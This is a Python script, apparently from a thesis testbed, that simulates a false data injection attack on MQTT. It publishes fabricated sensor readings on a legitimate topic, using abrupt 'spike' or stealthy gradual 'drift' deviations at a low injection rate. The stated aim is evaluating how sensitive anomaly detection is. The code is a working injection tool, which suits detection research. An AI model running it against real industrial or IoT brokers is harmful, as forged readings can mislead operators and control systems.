"""
False Data Injection (FDI) attack simulator (Chapter 3, Section 3.3.2).

The attacker publishes syntactically valid MQTT PUBLISH messages on a
legitimate sensor topic with a fabricated payload value. Two injection
strategies are provided, since real FDI attacks vary in how aggressively
they deviate from the true signal (this distinction matters directly for
Section 4.4's evaluation of detection sensitivity vs. false positives):

  * "spike": large, obviously-anomalous single-shot deviations. Easiest
    for a threshold-based detector to catch; useful as a sanity check
    that the pipeline works end to end.
  * "drift": small, gradually-growing deviations designed to blend into
    the sensor's normal drift pattern. This is the harder, more
    realistic case and is the one the threat model (Section 3.3.2)
    flags as difficult to distinguish from genuine calibration drift.

Usage:
    python attacks/fdi_attack.py --topic sensors/reactor1/temperature \
        --sensor-type temperature --strategy spike --duration 1800
"""
import argparse
import json
import random
import time

import paho.mqtt.client as mqtt

from sys import path as _syspath
import os as _os
_syspath.append(_os.path.join(_os.path.dirname(__file__), "..", "sensors"))
from publisher import SENSOR_PROFILES  # noqa: E402


class FDIAttacker:
    def __init__(self, broker_host, broker_port, topic, sensor_type,
                 strategy, rate_hz, qos, seed=None):
        if sensor_type not in SENSOR_PROFILES:
            raise ValueError(f"Unknown sensor type: {sensor_type}")
        self.topic = topic
        self.sensor_type = sensor_type
        self.profile = SENSOR_PROFILES[sensor_type]
        self.strategy = strategy
        self.rate_hz = rate_hz
        self.qos = qos
        self.rng = random.Random(seed)
        self.injected_count = 0
        self.drift_offset = 0.0

        self.client = mqtt.Client(client_id=f"attacker-fdi-{topic.replace('/', '_')}")
        self.client.connect(broker_host, broker_port, keepalive=60)

    def _craft_value(self) -> float:
        base = self.profile["base"]
        if self.strategy == "spike":
            # Large deviation: 3-6x the base value, clearly outside the
            # normal operating band.
            multiplier = self.rng.uniform(3.0, 6.0) * self.rng.choice([-1, 1])
            return round(base + base * multiplier * 0.3, 3)
        elif self.strategy == "drift":
            # Slowly-growing deviation that starts inside the normal band
            # and drifts out over the attack duration.
            self.drift_offset += self.rng.uniform(0.01, 0.05) * base
            return round(base + self.drift_offset, 3)
        else:
            raise ValueError(f"Unknown strategy: {self.strategy}")

    def _craft_payload(self) -> str:
        value = self._craft_value()
        return json.dumps(
            {
                "seq": -1,  # fabricated packets have no legitimate sequence context
                "sensor_type": self.sensor_type,
                "value": value,
                "unit": self.profile["unit"],
                "ts": round(time.time(), 3),
            }
        )

    def run(self, duration: float):
        self.client.loop_start()
        interval = 1.0 / self.rate_hz
        end_time = time.time() + duration
        print(f"[fdi] topic={self.topic} strategy={self.strategy} "
              f"rate={self.rate_hz}Hz duration={duration}s")
        try:
            while time.time() < end_time:
                payload = self._craft_payload()
                self.client.publish(self.topic, payload, qos=self.qos)
                self.injected_count += 1
                print(f"[fdi] injected #{self.injected_count} on {self.topic}: {payload}")
                time.sleep(interval)
        except KeyboardInterrupt:
            print("[fdi] stopped by user")
        finally:
            self.client.loop_stop()
            self.client.disconnect()
            print(f"[fdi] finished. {self.injected_count} fabricated messages injected")


def parse_args():
    parser = argparse.ArgumentParser(description="MQTT FDI attack simulator")
    parser.add_argument("--broker-host", default="127.0.0.1")
    parser.add_argument("--broker-port", type=int, default=1883)
    parser.add_argument("--topic", required=True)
    parser.add_argument("--sensor-type", required=True,
                         choices=list(SENSOR_PROFILES.keys()))
    parser.add_argument("--strategy", default="spike",
                         choices=["spike", "drift"])
    parser.add_argument("--rate", type=float, default=0.2,
                         help="injection rate in Hz (lower than the true "
                              "sensor rate is typical for a stealthy attacker)")
    parser.add_argument("--duration", type=float, default=1800)
    parser.add_argument("--qos", type=int, default=1, choices=[0, 1, 2])
    parser.add_argument("--seed", type=int, default=None)
    return parser.parse_args()


if __name__ == "__main__":
    args = parse_args()
    attacker = FDIAttacker(
        args.broker_host, args.broker_port, args.topic, args.sensor_type,
        args.strategy, args.rate, args.qos, args.seed,
    )
    attacker.run(args.duration)
